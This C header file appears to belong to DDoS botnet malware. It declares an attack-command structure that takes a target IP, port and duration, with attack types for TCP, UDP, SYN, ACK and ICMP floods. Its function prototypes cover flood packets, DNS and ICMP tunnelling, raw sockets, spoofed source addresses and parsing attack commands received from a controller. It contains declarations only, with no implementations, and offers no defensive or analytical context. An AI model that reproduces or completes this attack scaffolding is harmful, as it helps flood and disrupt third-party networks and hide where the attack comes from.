#ifndef ATTACK_PARSER_H
#define ATTACK_PARSER_H

#include <stdint.h>
#include <netinet/in.h>
#include <pthread.h>

typedef struct {
    uint8_t attack_type;
    uint32_t target_ip;
    uint16_t target_port;
    int duration;
    uint8_t flags[10];
    char flag_values[10][256];
} AttackCommand;

#define ATTACK_TCP   7
#define ATTACK_UDP   8  
#define ATTACK_SYN   9
#define ATTACK_ACK   10
#define ATTACK_HOME  11
#define ATTACK_ICMP  12

// Main attack execution
void execute_attack(const AttackCommand* cmd);

// Individual attack methods
void execute_tcp_attack(const AttackCommand* cmd);
void execute_udp_attack(const AttackCommand* cmd);
void execute_syn_attack(const AttackCommand* cmd);
void execute_ack_attack(const AttackCommand* cmd);
void execute_home_attack(const AttackCommand* cmd);
void execute_icmp_attack(const AttackCommand* cmd);

// Attack helper functions
void send_tcp_fragment(int sock, struct sockaddr_in* dest, uint16_t offset, uint16_t flags, uint8_t ttl, uint8_t syn, uint8_t fin, uint8_t rst, uint8_t ack);
void send_udp_flood_packet(int sock, struct sockaddr_in* dest);
void send_dns_tunnel_packet(int sock, struct sockaddr_in* dest);
void send_fin_packet(int sock, struct sockaddr_in* dest);
void send_ack_scan_packet(int sock, struct sockaddr_in* dest);
void send_icmp_tunnel_packet(int sock, struct sockaddr_in* dest);

// Raw socket functions
int init_raw_socket();
void send_raw_packet(int sock, const void* packet, size_t len, struct sockaddr_in* dest);
uint32_t get_spoofed_ip();
unsigned short calculate_checksum(unsigned short *ptr, int nbytes);

// Command parsing
int parse_attack_command(const uint8_t* data, size_t len, AttackCommand* cmd);

#endif
